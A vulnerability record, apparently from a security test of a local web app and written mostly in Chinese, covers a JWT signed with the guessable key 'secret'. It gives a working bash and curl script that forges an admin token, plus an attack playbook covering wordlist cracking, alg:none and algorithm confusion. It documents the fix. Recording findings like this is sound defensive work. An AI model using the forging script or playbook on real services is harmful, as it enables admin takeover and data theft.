# VULN-020 JWT 弱签名密钥 `secret` → 伪造任意 token → 管理员接管

- type: Weak-Secret / Broken-Authentication / JWT / Privilege-Escalation
- discovered_round: 7
- severity: critical
- endpoint: POST /api/tokens + 所有接受 Bearer JWT 的端点
- repro:
  ```bash
  # 1) 任意用户签发 JWT(HS256): payload={"sub":2,"username":"mallory","iat":...}
  # 2) 离线爆破: 对 "header.payload" 做 HMAC-SHA256(key) 与签名段比对，词表命中 key="secret"
  # 3) 伪造 admin(sub=1):
  b64url(){ printf '%s' "$1" | base64 -w0 | tr '+/' '-_' | tr -d '='; }
  H=$(b64url '{"alg":"HS256","typ":"JWT"}'); P=$(b64url '{"sub":1,"username":"admin","iat":1784205479}')
  SIG=$(printf '%s' "$H.$P" | openssl dgst -sha256 -hmac secret -binary | base64 -w0 | tr '+/' '-_' | tr -d '=')
  curl -s http://localhost:3000/api/admin/users -H "Authorization: Bearer $H.$P.$SIG"
  ```
- evidence: 词表命中 `secret`；伪造 sub:1 token 打 `/api/admin/users` → 200 全量用户列表；建笔记返回 `userId:1`；无账号也可凭空签发 admin token（200）。payload 无 `exp`/`nbf`，永不过期。
- root_cause_guess: JWT 签名密钥硬编码为常见弱字符串 `secret`；未加 `exp`。
- attack_prompt: 见 JWT 先解 header/payload：①`HS*` 优先弱密钥爆破（`secret`/`changeme`/`jwt_secret`/项目名/`your-256-bit-secret` 词表 + hashcat 16500），命中即可伪造任意 claim；`RS*` 试算法混淆(公钥当 HMAC 密钥)与 `alg:none`。②改身份/权限字段(`sub`/`userId`/`role`)重签，打权限端点(`/admin/*`)验证 200=接管。③无 `exp` 放大影响。判据：密钥可猜/可爆则签名校验再对也无意义；用一枚合法 token 离线跑词表最省事。
- status: fixed-in-round-8 (regression-verified by attacker: wordlist crack fails = strong secret; alg:none and old-'secret' forgery both 401; token now includes exp ~7d)
